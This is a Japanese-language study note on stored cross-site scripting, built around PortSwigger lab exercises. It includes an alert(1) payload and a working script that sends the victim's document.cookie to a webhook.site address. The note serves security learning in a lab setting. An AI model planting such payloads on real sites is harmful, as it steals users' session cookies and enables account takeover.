# Stored XSS
[Stored XSSの解説サイト](https://portswigger.net/web-security/cross-site-scripting/stored)

## 概要

ブログサービスに投稿すると、他ユーザーにコメントを表示できるとする。

下記のように投稿すると、ブログサービスは```<p>This post was extremely helpful.</p>```を返答することが想定される。

```text
POST /post/comment HTTP/1.1 Host: vulnerable-website.com Content-Length: 100 postId=3&comment=This+post+was+extremely+helpful.&name=Carlos+Montoya&email=carlos%40normal-user.net
```

ここで、commentが```<script>/* Bad stuff here... */</scrip>```と仕組まれていて、そのままサービス内DBに保存されると、閲覧した他ユーザーのブラウザ上で任意スクリプトが実行されることになる。


## Lab: Stored XSS into HTML context with nothing encoded

[link](https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded)

ブログの記事にコメントを投稿できるサービスで、コメント欄に```<script>alert(1);</script>```と投稿するとクリアできた。


## Lab: Exploiting cross-site scripting to steal cookies

[link](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies)

ブログのコメント欄にstored XSSを仕込んで、クッキーを盗み取る。
クッキーの送信先は[webhook.site](https://webhook.site/#!/59985c26-45d9-45f1-8e0b-8cfc378b69ba)を指定すると良さそうだ。

```text
<script>
fetch('https://webhook.site/59985c26-45d9-45f1-8e0b-8cfc378b69ba', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```

